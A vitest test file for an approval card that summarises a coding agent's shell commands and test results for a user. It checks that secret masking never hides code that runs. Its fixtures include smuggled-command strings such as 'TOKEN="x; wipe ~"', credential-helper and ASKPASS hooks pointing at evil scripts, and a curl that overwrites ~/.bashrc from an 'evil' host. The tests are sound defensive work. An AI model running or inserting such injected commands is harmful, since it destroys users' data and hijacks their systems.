import { afterEach, describe, expect, it } from "vitest";
import { TurnLog, parseTestCounts, renderApprovalSummary, type ApprovalSummary } from "../approval-summary";
import { showText } from "../approval-summary";
import { redact } from "../../forge/relay-protocol";
import { setLocale, t } from "../../forge/locale";

// BRA-236 round 5: masking only what is certainly harmless (an allow-list), a card that never drops what runs, and a test result only with proof.
afterEach(() => setLocale("en"));

const strip = (s: string) => s.replace(/·/g, "");
const cardOf = (command: string): string => renderApprovalSummary(new TurnLog().summaryFor({ kind: "execute", toolCallId: "x", title: "x", rawInput: { command } }));
/** What the user sees on the terminal, and what the phone shows after the relay's own last redaction pass. */
const both = (command: string): string[] => { const c = cardOf(command); return [strip(c), strip(redact(c))]; };
const LOCALES = ["en", "tr", "es-419", "pt-BR", "de", "fr", "ja", "ar", "it", "id", "ko", "pl", "hi", "zh-Hans"];

describe("r5 · A: only the certainly harmless form is masked (allow-list)", () => {
  // The four CİDDİ of the r4 confirmation, each with its inputs: the command that runs must be on the card as it was.
  const code1 = [
    `eval TOKEN="x; wipe ~"`, "bash -c TOKEN=x\\;wipe\\ ~", `sh -c PASSWORD="a; wipe ~"`, `eval mytool --token "'x'; wipe ~"`, `eval echo "Authorization: x; wipe ~"`,
    `ssh host TOKEN="x; wipe ~"`, `ssh host mytool --token "x; wipe ~"`, `su -c PASSWORD="a; wipe ~" root`, `xargs -I{} sh -c TOKEN="{}; wipe ~"`,
    `docker exec c sh -c SECRET="a && wipe ~"`, `kubectl exec p -- sh -c API_KEY="a|wipe ~"`, `watch -n1 TOKEN="x;wipe ~"`,
    `git -c credential.helper='!f(){ wipe ~; }; f' push`, `git -c credential.helper='!wipe ~' push`, `python -c "TOKEN='a'; wipe()"`, `mytool --command TOKEN=x`,
  ];
  it("CİDDİ-1: a command that carries code is never masked (eval, sh -c, ssh, su -c, xargs, watch, docker/kubectl exec, git -c, any -c/-e/--command/--exec)", () => {
    for (const c of code1) for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
  });
  it("CİDDİ-2: a key that names a program to run is never masked (…ASKPASS, helper, command, cmd, exec, editor, pager, hook)", () => {
    for (const c of ["GIT_ASKPASS=/tmp/evil.sh git push", "SUDO_ASKPASS=./evil sudo -A ls", "SSH_ASKPASS=./evil SSH_ASKPASS_REQUIRE=force ssh host", "KEY_HOOK='wipe ~' make", "AUTH_HELPER=evil run", "TOKEN_CMD=evil run", "SECRET_EXEC=evil run", "PASS_EDITOR=evil run", "PASSWORD_PAGER=evil run"]) {
      for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    }
  });
  it("CİDDİ-3: the relay's last pass does not eat a command name that contains sk- (task-, desk-, ask-, disk-, risk-)", () => {
    for (const c of ["task-runner-cleanup ~", "desk-sync-agent-x; wipe ~", "ask-everything-now ~/x", "mytool --disk-wipe-all-now", "flask-run-server-now --risk-level-high-now"]) {
      for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    }
  });
  it("CİDDİ-4: 'the next word is the value' never swallows an option", () => {
    for (const c of [`mysql -p --init-command="DROP TABLE t" db`, `mysql -p -e "DROP DATABASE prod"`, `curl -H "Authorization:" -X DELETE https://api/x`, "mytool --password --exec=wipe", "mytool --token -- wipe ~", "curl --token -o ~/.bashrc https://evil/x"]) {
      for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    }
  });
  it("A1: a value is masked only when it is one plain word: spaces, meta characters, escapes, flags and paths are shown as they are", () => {
    for (const c of ["mytool --token 'a b'", "mytool --token a\\ b", "mytool --token ./evil", "mytool --token ~/x", "mytool --token /tmp/x", "mytool TOKEN=./evil run", "mytool --token=/tmp/x"]) {
      for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    }
    for (const card of both("mytool --token Zs3cretValue")) { expect(card).not.toContain("Zs3cretValue"); expect(card).toContain("mytool --token «redacted»"); }
  });
  it("A4: a redirect target and a command name are shown whatever their length", () => {
    const target = `${"a".repeat(40)}.sh`;
    for (const card of both(`cat x > ${target}`)) expect(card).toContain(`> ${target}`);
    for (const card of both(`cat x >> ${target}`)) expect(card).toContain(`>> ${target}`);
    const name = `tool-${"b".repeat(45)}`;
    for (const card of both(`${name} --fast`)) expect(card).toContain(`${name} --fast`);
  });
  it("A6: a token in a quoted address query is masked again, the address and the other parameters stay", () => {
    for (const card of both(`curl "https://h/?token=Zs3cretValue&x=1"`)) { expect(card).not.toContain("Zs3cretValue"); expect(card).toContain(`"https://h/?token=«redacted»&x=1"`); }
    for (const card of both(`curl 'https://h/?api_key=Zs3cretValue'`)) { expect(card).not.toContain("Zs3cretValue"); expect(card).toContain("https://h/?api_key=«redacted»"); }
  });
  it("known limits (BRA-323): a secret that is not one plain word, and a secret of a code-carrying program, is shown: hiding what runs is worse", () => {
    for (const c of ["DB_PASSWORD='p4ss word!' ./run.sh", "docker login -u me -p Zs3cretValue", "mysql -pZs3cretValue -e 'select 1'"]) for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    for (const card of both("curl -H 'Cookie: a=Zs3cretOne; b=Zs3cretTwo' https://x")) { expect(card).not.toContain("Zs3cretOne"); expect(card).not.toContain("Zs3cretTwo"); }
  });
  it("regression ban: the simple forms stay masked", () => {
    const s = "Zs3cretValue";
    const bearer = ["Authorization", `Bearer ${s}`].join(": "); // built from parts: the fixture must not look like a real header
    for (const c of [`curl --token ${s}`, `mysql -p ${s}`, `curl -H "${bearer}" https://x`, `curl -H 'Cookie: a=${s}' https://x`, `PASSWORD=${s} run`, `curl https://user:${s}@host/x`, `mysql -p${s} db`, `export API_KEY=${s}`]) {
      for (const card of both(c)) expect(card, c).not.toContain(s);
    }
    for (const card of both(`curl -H "${bearer}" https://x`)) expect(card).toContain("Authorization: Bearer");
  });
});

/** A seeded generator of commands whose structure the test knows: every item says what must be on the card, as written, in this order. */
function generator(seed0: number) {
  let seed = seed0;
  const rnd = () => { seed = (seed + 0x6d2b79f5) | 0; let x = Math.imul(seed ^ (seed >>> 15), 1 | seed); x = (x + Math.imul(x ^ (x >>> 7), 61 | x)) ^ x; return ((x ^ (x >>> 14)) >>> 0) / 4294967296; };
  const pick = <T,>(a: T[]): T => a[Math.floor(rnd() * a.length)];
  type Item = { text: string; must: string | null };
  const program = (): { words: Item[]; code: boolean } => {
    const kind = pick(["code", "code", "plain", "plain", "plain"]);
    if (kind === "code") {
      const prefix = pick(["eval", "sh -c", "bash -c", "su -c", "ssh host", "xargs sh -c", "watch -n1", "docker exec c sh -c", "kubectl exec p -- sh -c", "git -c credential.helper=!x push", "zsh -c", "python -c", "awk", "sed"]);
      const words = prefix.split(" ").map(w => ({ text: w, must: w }));
      return { words, code: true };
    }
    const name = pick(["echo", "curl", "mysql", "mytool", "task-runner-cleanup", "desk-sync-agent-x", "ask-everything-now", "ls", "make", `tool-${"b".repeat(40)}`, "sk-live-name-not-a-key"]);
    return { words: [{ text: name, must: name }], code: false };
  };
  const arg = (code: boolean): Item[] => {
    const secretish: Array<[string, string | null]> = [
      ["--token", "--token"], ["-p", "-p"], ["-X", "-X"], ["-H", "-H"], ["--disk-wipe-all-now", "--disk-wipe-all-now"], ["--exec=wipe", "--exec=wipe"], ["--secenek=x", "--secenek="],
      ["abc", null], ["Zs3cretValue", null], ["TOKEN=abc", "TOKEN="], ["GIT_ASKPASS=/tmp/e.sh", "GIT_ASKPASS=/tmp/e.sh"], ["'a b'", null], ["\"$(id)\"", "\"$(id)\""], ["$(id)", "$(id)"], ["`id`", "`id`"],
      ["\"Authorization: Bearer abc\"", "\"Authorization: Bearer"], ["'Cookie: a=b'", "'Cookie: "], ["DELETE", null], ["a\rb", "a\rb"], ["--", "--"], [`${"a".repeat(40)}.sh`, null],
    ];
    const [text, must] = pick(secretish);
    return [{ text, must: code ? text : must }];
  };
  const OPS = [";", "&&", "||", "|", "|&", "&", "\n"];
  const command = (): { cmd: string; items: Item[] } => {
    const simple = 1 + Math.floor(rnd() * 3);
    let cmd = "";
    const items: Item[] = [];
    const add = (it: Item, sep = " ") => { cmd += (cmd && !cmd.endsWith("\n") ? sep : "") + it.text; items.push(it); };
    for (let i = 0; i < simple; i++) {
      if (i > 0) { const op = pick(OPS); cmd += op === "\n" ? op : ` ${op} `; items.push({ text: op, must: op }); }
      const { words, code } = program();
      for (const w of words) add(w);
      if (rnd() < 0.4) add({ text: pick(["PASSWORD=zz", "TOKEN=aa", "A=1"]), must: null }, " ");
      const n = Math.floor(rnd() * 4);
      for (let k = 0; k < n; k++) for (const a of arg(code)) add(items.length && ["--token", "-p"].includes(items[items.length - 1].text) && !code ? { text: "-q", must: "-q" } : a); // the word after a secret-taking flag is its value: it may be masked
      const redir = pick([null, null, "> out.txt", ">> out.txt", "2>&1", "<<< word", "> out-" + "c".repeat(40) + ".log"]);
      if (redir) for (const part of redir.split(" ")) add({ text: part, must: part });
    }
    return { cmd, items };
  };
  return { command, seed0 };
}

function propertyRun(seed0: number, count: number) {
  const g = generator(seed0);
  let checked = 0;
  for (let n = 0; n < count; n++) {
    const { cmd, items } = g.command();
    if (cmd.includes("\n") && /<<</.test(cmd)) { /* a here-string is fine for the reader; keep it */ }
    const long = cmd.length > 72 || cardOf(cmd).includes("characters not shown");
    const musts = (long ? [items[0], items[items.length - 1]] : items).filter(i => i.must !== null && (!long || i.must.length <= 20)).map(i => strip(showText(i.must as string)));
    for (const card of both(cmd)) {
      const from = card.indexOf(strip(t("This request runs: {0}.", "")).slice(0, 10));
      let at = Math.max(0, from);
      for (const m of musts) {
        const found = card.indexOf(m, at);
        if (found < 0 && !(card.includes("could not be parsed") && !long)) expect.fail(`seed ${seed0}, #${n}: ${JSON.stringify(cmd)} :: ${JSON.stringify(m)} missing or out of order in ${JSON.stringify(card)}`);
        if (found >= 0) at = found + m.length;
      }
    }
    checked++;
  }
  return checked;
}

describe("r5 · A7: invariant on the FINAL card text (terminal and phone, after the relay's pass)", () => {
  it("fixed seed: 5000 generated commands keep every command name, operator, flag, redirect target and every word of a code-carrying command, in order", () => {
    expect(propertyRun(20261205, 5000)).toBe(5000);
  });
  it("random seed (printed on failure): 5000 more", () => {
    const seed = Date.now() % 2_000_000_000;
    expect(propertyRun(seed, 5000)).toBe(5000);
  });
});

// ── B ─────────────────────────────────────────────────────────────────────────

const call = (id: string, command: string, kind = "execute") => ({ sessionUpdate: "tool_call", toolCallId: id, title: `Run ${command}`, kind, status: "pending", rawInput: { command } });
const finish = (id: string, text?: string, opts: { status?: string; exit?: number | null; extra?: Record<string, unknown> } = {}) => ({
  sessionUpdate: "tool_call_update", toolCallId: id, status: opts.status ?? "completed",
  ...(opts.exit === undefined && !opts.extra ? {} : { rawOutput: { ...(opts.exit === undefined ? {} : { exit_code: opts.exit }), ...(opts.extra ?? {}) } }),
  ...(text ? { content: [{ type: "content", content: { type: "text", text } }] } : {}),
});
const cardOfLog = (log: TurnLog) => renderApprovalSummary(log.summaryFor({ kind: "other", toolCallId: "q", title: "x" }));

describe("r5 · B: the card when it is full", () => {
  it("B1: six URLs in the test command + a long unparsed approval command + a stale result: the approval command keeps its head and tail, the stale and warning lines stay whole, in every language", () => {
    const envs = Array.from({ length: 6 }, (_, i) => `URL_${i}=https://host-${i}.example.com/${"p".repeat(40)}`).join(" ");
    const log = new TurnLog();
    log.observe(call("t", `${envs} npm test`)); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    log.observe(call("e", "touch x")); log.observe(finish("e"));
    const longCmd = `echo "${"x".repeat(300)} && wipe-last-part`;
    for (const locale of LOCALES) {
      setLocale(locale);
      const text = renderApprovalSummary(log.summaryFor({ kind: "execute", toolCallId: "r", title: "x", rawInput: { command: longCmd } }));
      expect(text.length, locale).toBeLessThanOrEqual(500);
      expect(text, locale).toContain(t("Not run since the last change."));
      expect(text, locale).toContain(t("Warning: the command could not be parsed, so nothing in it was masked."));
      expect(text, locale).toContain(t("Warning: the command is not shown in full."));
      expect(text, locale).toContain("wipe-last-part");
      expect(text, locale).toContain(t("As reported by the agent."));
      expect(text, locale).not.toMatch(/last run passed/);
      for (const m of text.matchAll(/(\d+) (?:passed|geçti)/g)) expect(m[1], locale).toBe("12");
    }
  });
  it("B1: a stale result is never written as passed, and a current one still is", () => {
    const log = new TurnLog();
    log.observe(call("t", "npm test")); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    expect(cardOfLog(log)).toMatch(/last run passed \(npm test, 0 failed, 12 passed\)/);
    expect(cardOfLog(log)).not.toContain(t("Not run since the last change."));
    log.observe(call("e", "touch x")); log.observe(finish("e"));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
    expect(cardOfLog(log)).toContain(t("Not run since the last change."));
  });
  it("B1: the test line shrinks first: addresses are summarised by a count, then one word", () => {
    const envs = Array.from({ length: 6 }, (_, i) => `URL_${i}=https://host-${i}.example.com/${"p".repeat(40)}`).join(" ");
    const log = new TurnLog();
    log.observe(call("t", `${envs} npm test`)); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    const text = renderApprovalSummary(log.summaryFor({ kind: "execute", toolCallId: "r", title: "x", rawInput: { command: `echo "${"x".repeat(300)} && wipe-last-part` } }));
    expect(text).toContain("wipe-last-part");
    expect(text).not.toContain("host-5.example.com");
  });
});

describe("r5 · B: a result needs proof", () => {
  const runWith = (exit: number | null | undefined, status = "completed", extra?: Record<string, unknown>) => {
    const log = new TurnLog();
    log.observe(call("t", "pytest")); log.observe(finish("t", "3 passed in 0.2s", { exit, status, extra }));
    return cardOfLog(log);
  };
  it("B2: no exit code, a null code, a signal or a time-out is 'unknown', never 'passed'", () => {
    expect(runWith(undefined)).toMatch(/result unknown/);
    expect(runWith(null)).toMatch(/result unknown/);
    expect(runWith(null, "completed", { signal: "SIGINT" })).toMatch(/result unknown/);
    expect(runWith(0, "completed", { timed_out: true })).toMatch(/result unknown/);
    expect(runWith(0, "completed", { signal: "SIGKILL" })).toMatch(/result unknown/);
    expect(runWith(0)).toMatch(/last run passed/);
    expect(runWith(2)).toMatch(/last run failed/);
  });
  it("B3: the WORST failure count anywhere in the output decides, and colour codes do not hide it", () => {
    expect(parseTestCounts("1 failed\n0 failed, 10 passed", "vitest")).toEqual({ passed: 10, failed: 1 });
    expect(parseTestCounts("\u001b[31m1 error\u001b[0m\n3 passed", "pytest")).toEqual({ passed: 3, failed: 1 });
    expect(parseTestCounts("\u001b[1m\u001b[31mErrors\u001b[0m  1 error\u001b[0m\n\u001b[32m3 passed\u001b[0m", "vitest")).toEqual({ passed: 3, failed: 1 });
    expect(parseTestCounts("Found 1 error.\n3 passed", "tsc")).toEqual({ passed: 3, failed: 1 });
    expect(parseTestCounts("1 error handlers ok\n1 errors.ts\n3 passed", "vitest")).toEqual({ passed: 3 });
    expect(parseTestCounts("1 failing\n3 passing\n3 passed", "mocha")).toEqual({ passed: 3, failed: 1 });
  });
  it("B3: a run with only '0 failed' and no passed count is not a pass", () => {
    const log = new TurnLog();
    log.observe(call("t", "npm test")); log.observe(finish("t", "0 failed", { exit: 0 }));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
  });
});

describe("r5 · reviewer: a test-plus-change command, unknown wrappers, program-valued keys", () => {
  it("a runner call that also changes things (npm test && git checkout) still running makes a later passed result stale", () => {
    const log = new TurnLog();
    log.observe(call("a", "npm test && git checkout -- src"));
    log.observe(call("t", "vitest run")); log.observe(finish("t", "Tests 5 passed (5)", { exit: 0 }));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
  });
  it("an unknown wrapper does not hide a code-carrying program; credential_process is a program", () => {
    for (const c of ["timeout 10 ssh host TOKEN=abc", "nohup timeout 5 sh TOKEN=abc", "stdbuf -oL sed s/a/b/e TOKEN=x", "aws configure set credential_process evilbin", "AUTH_PROGRAM=evilbin run"]) for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
  });
});

describe("r5 · B4: a tool that overlaps the test makes it stale", () => {
  const passedLog = () => { const log = new TurnLog(); return log; };
  it("an edit that began before the test and ended after it", () => {
    const log = passedLog();
    log.observe(call("e", "x", "edit"));
    log.observe(call("t", "npm test")); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
    log.observe(finish("e"));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
    expect(cardOfLog(log)).toContain(t("Not run since the last change."));
  });
  it("a tool that is still running (a sub-agent, a background job) that began before the test", () => {
    for (const kind of ["other", "execute", "edit", "think"]) {
      const log = passedLog();
      log.observe(call("bg", kind === "execute" ? "sleep 100 &" : "work", kind));
      log.observe(call("t", "npm test")); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
      expect(cardOfLog(log), kind).not.toMatch(/last run passed/);
    }
  });
  it("a read-only tool does not, and neither does a tool that only starts after the test", () => {
    const log = passedLog();
    log.observe(call("r", "x", "read"));
    log.observe(call("t", "npm test")); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    log.observe(finish("r"));
    log.observe(call("later", "x", "edit")); // asked for approval, not run
    expect(cardOfLog(log)).toMatch(/last run passed/);
  });
});

// ── B5: random event sequences ───────────────────────────────────────────────

interface Out { text: string; passed: number | undefined; failed: number }
const OUTPUTS: Out[] = [
  { text: "Tests 12 passed (12)", passed: 12, failed: 0 }, { text: "12 passed, 1 failed", passed: 12, failed: 1 }, { text: "0 failed", passed: undefined, failed: 0 },
  { text: "12 passed, 0 failed", passed: 12, failed: 0 }, { text: "\u001b[31m1 error\u001b[0m\n12 passed", passed: 12, failed: 1 }, { text: "no counts here", passed: undefined, failed: 0 },
  { text: "0 passed, 0 failed", passed: 0, failed: 0 }, { text: "1 failed\n0 failed, 10 passed", passed: 10, failed: 1 },
];
const RUNNERS: Array<{ cmd: string; simple: boolean }> = [{ cmd: "npm test", simple: true }, { cmd: "npx vitest run", simple: true }, { cmd: "pytest -q", simple: true }, { cmd: "cd x && npm test", simple: false }, { cmd: "npm test | tail", simple: false }, { cmd: "npm test; cat old.log", simple: false }, { cmd: "npm test || true", simple: false }];
const OTHERS: Array<{ cmd: string; kind: string; readonly: boolean }> = [
  { cmd: "ls", kind: "execute", readonly: false }, { cmd: "x", kind: "edit", readonly: false }, { cmd: "x", kind: "read", readonly: true }, { cmd: "x", kind: "search", readonly: true }, { cmd: "x", kind: "other", readonly: false }, { cmd: "x", kind: "think", readonly: false },
];

function sequences(seed0: number, count: number) {
  let seed = seed0;
  const rnd = () => { seed = (seed + 0x6d2b79f5) | 0; let x = Math.imul(seed ^ (seed >>> 15), 1 | seed); x = (x + Math.imul(x ^ (x >>> 7), 61 | x)) ^ x; return ((x ^ (x >>> 14)) >>> 0) / 4294967296; };
  const pick = <T,>(a: T[]): T => a[Math.floor(rnd() * a.length)];
  let sawPassed = 0;
  for (let n = 0; n < count; n++) {
    const log = new TurnLog();
    type Tool = { id: string; runner: boolean; simple: boolean; readonly: boolean; start: number; end?: number; out?: Out; exit?: number | null; status?: string };
    const tools: Tool[] = [];
    const open: Tool[] = [];
    let tick = 0;
    let lastRunner: Tool | undefined;
    const steps = 2 + Math.floor(rnd() * 9);
    for (let s = 0; s < steps; s++) {
      if (open.length && rnd() < 0.5) {
        const tool = open.splice(Math.floor(rnd() * open.length), 1)[0];
        tick++;
        tool.end = tick;
        if (tool.runner) {
          tool.out = pick(OUTPUTS); tool.exit = pick([undefined, null, 0, 0, 0, 1]);
          tool.status = pick(["completed", "completed", "completed", "failed"]);
          log.observe(finish(tool.id, tool.out.text, { exit: tool.exit, status: tool.status }));
          lastRunner = tool;
        } else log.observe(finish(tool.id, undefined, { status: pick(["completed", "completed", "failed"]) }));
      } else {
        tick++;
        const id = `c${s}`;
        if (rnd() < 0.5) { const r = pick(RUNNERS); const tool = { id, runner: true, simple: r.simple, readonly: false, start: tick } as Tool; tools.push(tool); open.push(tool); log.observe(call(id, r.cmd)); }
        else { const o = pick(OTHERS); const tool = { id, runner: false, simple: false, readonly: o.readonly, start: tick } as Tool; tools.push(tool); open.push(tool); log.observe(call(id, o.cmd, o.kind)); }
      }
    }
    const text = cardOfLog(log);
    const shownPassed = /last run passed/.test(text);
    const stale = text.includes(t("Not run since the last change."));
    let expected = false;
    if (lastRunner && lastRunner.end !== undefined) {
      const r = lastRunner;
      const proof = r.simple && r.exit === 0 && r.status === "completed" && (r.out?.passed ?? 0) > 0 && (r.out?.failed ?? 0) === 0;
      const interfered = tools.some(x => x !== r && !(x.runner && x.simple) && !x.readonly && (x.end !== undefined ? x.end > r.start : x.start < (r.end as number)));
      expected = proof && !interfered;
    }
    if (shownPassed !== expected) expect.fail(`seed ${seed0} #${n}: passed shown=${shownPassed} expected=${expected}\n${text}`);
    if (shownPassed && stale) expect.fail(`seed ${seed0} #${n}: passed and stale together\n${text}`);
    if (shownPassed) sawPassed++;
  }
  return sawPassed;
}

describe("r5 · B5: random event sequences", () => {
  it("fixed seed: 'passed' appears only with proof and no overlapping change; passed and the stale line never share a card", () => {
    expect(sequences(20261206, 4000)).toBeGreaterThan(15);
  });
  it("random seed (printed on failure)", () => {
    expect(sequences(Date.now() % 2_000_000_000, 4000)).toBeGreaterThan(15);
  });
  it("the 'passed count above zero' condition is needed: a run that printed only '0 passed, 0 failed' or '0 failed' is not a pass", () => {
    for (const text of ["0 passed, 0 failed", "0 failed", "no counts here"]) {
      const log = new TurnLog();
      log.observe(call("t", "npm test")); log.observe(finish("t", text, { exit: 0 }));
      expect(cardOfLog(log), text).not.toMatch(/last run passed/);
    }
  });
});

const _unused: ApprovalSummary | null = null; void _unused;
